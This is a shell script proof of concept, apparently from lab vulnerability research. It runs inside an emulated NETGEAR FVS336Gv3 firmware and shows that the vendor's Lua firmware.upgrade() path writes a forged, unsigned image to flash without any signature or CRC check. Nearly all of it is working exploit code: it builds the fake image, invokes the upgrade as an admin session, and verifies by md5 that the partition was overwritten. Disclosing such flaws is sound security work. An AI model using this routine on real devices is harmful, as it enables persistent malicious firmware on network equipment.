#!/bin/sh
# B13-08 / NETGEAR FVS336Gv3 4.3.3-6 - in-guest PoC, run as root through the lab serial channel of the
# emulated device.  The vendor web handler settings_backup.htm:19-20 does exactly
#     filename = "/tmp/upload/" .. cgilua.cookies.get("TeamF1Login")
#     firmware.upgrade(filename)
# with the file that the HTTP multipart parser (cgilua/post.lua) stored unverified in /tmp/upload/.
# Here the forged image is placed in /tmp/upload/ directly and the vendor Lua library
# (share/lua/5.1/teamf1lualib/firmware.lua -> libfirmwareLib.so callFirmwareUpgrade -> bin/upgrade
# -> upgradeCopy.sh / upgradePrep.sh / upgradeCustom.sh / flashappimage -> mtd_debug) is executed
# unmodified by the firmware's own interpreter on a forged image that carries no signature, CRC or
# valid header.  The flash is RAM (tmpfs file -> loop -> block2mtd) and reboot() is a logging stub.
# firmware.upgrade() first tests the global ACCESS_LEVEL that the web framework sets from the
# logged-in session (0 = admin); step 3a shows the deny branch without it, step 3b sets it to 0 as
# the framework does for an authenticated administrator (settings_backup.htm:12 asks for the same).
export PATH=/sbin:/bin:/usr/sbin:/usr/bin:/pfrm2.0/bin
export LD_LIBRARY_PATH=/pfrm2.0/lib
echo "== [1] emulated flash partitions"; cat /proc/mtd
echo "== [2] forged image: 64-byte header + marker lines + a copy of the vendor busybox"
printf 'NS01LTPA.9.9.9-POC-LAB-UNSIGNED-IMAGE-B13-08-NO-SIGNATURE' > /tmp/lab-evil.img
dd if=/dev/zero bs=1 count=$((64 - $(wc -c < /tmp/lab-evil.img))) >> /tmp/lab-evil.img 2>/dev/null
i=0
while [ $i -lt 24 ]; do
  printf 'PWNED-FVS336Gv3-UNSIGNED-IMAGE-%04d: no signature, no CRC, no version check\n' $i
  i=$((i+1))
done >> /tmp/lab-evil.img
cat /bin/busybox >> /tmp/lab-evil.img
SIZE=$(wc -c < /tmp/lab-evil.img)
echo "forged image: $SIZE bytes"; md5sum /tmp/lab-evil.img
echo "md5 of the bytes after the 64-byte header (what flashappimage writes):"
tail -c +65 /tmp/lab-evil.img | md5sum
echo "md5 of /dev/mtd2 before the upgrade (first $((SIZE-64)) bytes):"
head -c $((SIZE-64)) /dev/mtd2 | md5sum
mkdir -p /tmp/upload && cp /tmp/lab-evil.img /tmp/upload/labpoc
echo "== [3a] firmware.upgrade() without an admin session (ACCESS_LEVEL unset)"
LUA_PATH='/pfrm2.0/share/lua/5.1/?.lua;/pfrm2.0/share/lua/5.1/?/init.lua;;' LUA_CPATH='/pfrm2.0/lib/?.so;;' \
  /pfrm2.0/bin/lua -e 'require "teamf1lualib/firmware"; print("firmware.upgrade(/tmp/upload/labpoc) returned:", firmware.upgrade("/tmp/upload/labpoc"))'
echo "== [3b] firmware.upgrade() as an authenticated admin session (ACCESS_LEVEL=0)"
T0=$(cut -d. -f1 /proc/uptime)
LUA_PATH='/pfrm2.0/share/lua/5.1/?.lua;/pfrm2.0/share/lua/5.1/?/init.lua;;' LUA_CPATH='/pfrm2.0/lib/?.so;;' \
  /pfrm2.0/bin/lua -e 'ACCESS_LEVEL=0; require "teamf1lualib/firmware"; print("firmware.upgrade(/tmp/upload/labpoc) returned:", firmware.upgrade("/tmp/upload/labpoc"))'
echo "lua rc=$? after $(( $(cut -d. -f1 /proc/uptime) - T0 ))s"
# upgradeCustom.sh:11 leaves an endless "ledctrl test blink" loop behind; stop it so the log stays readable
for p in $(ps | grep -E 'upgradeCustom|ledctrl' | grep -v grep | awk '{print $1}'); do kill -9 $p 2>/dev/null; done
echo "== [4] device state right after the call"
ls /mnt/tmpfs/ | tr '\n' ' '; echo
ps | grep -E 'flash|upgrade|ledctrl|httpd|cgi|reboot|lua' | grep -v grep
echo "-- reboot stub log --"; cat /tmp/lab-reboot.log 2>/dev/null
echo "== [5] app partition /dev/mtd2 after the upgrade"
echo "-- first 384 bytes of /dev/mtd2 --"
dd if=/dev/mtd2 bs=64 count=6 2>/dev/null | strings | head -6
echo "-- md5 read back from /dev/mtd2 ($((SIZE-64)) bytes) --"
head -c $((SIZE-64)) /dev/mtd2 | md5sum
echo "-- md5 of the forged image after its 64-byte header --"
tail -c +65 /tmp/lab-evil.img | md5sum
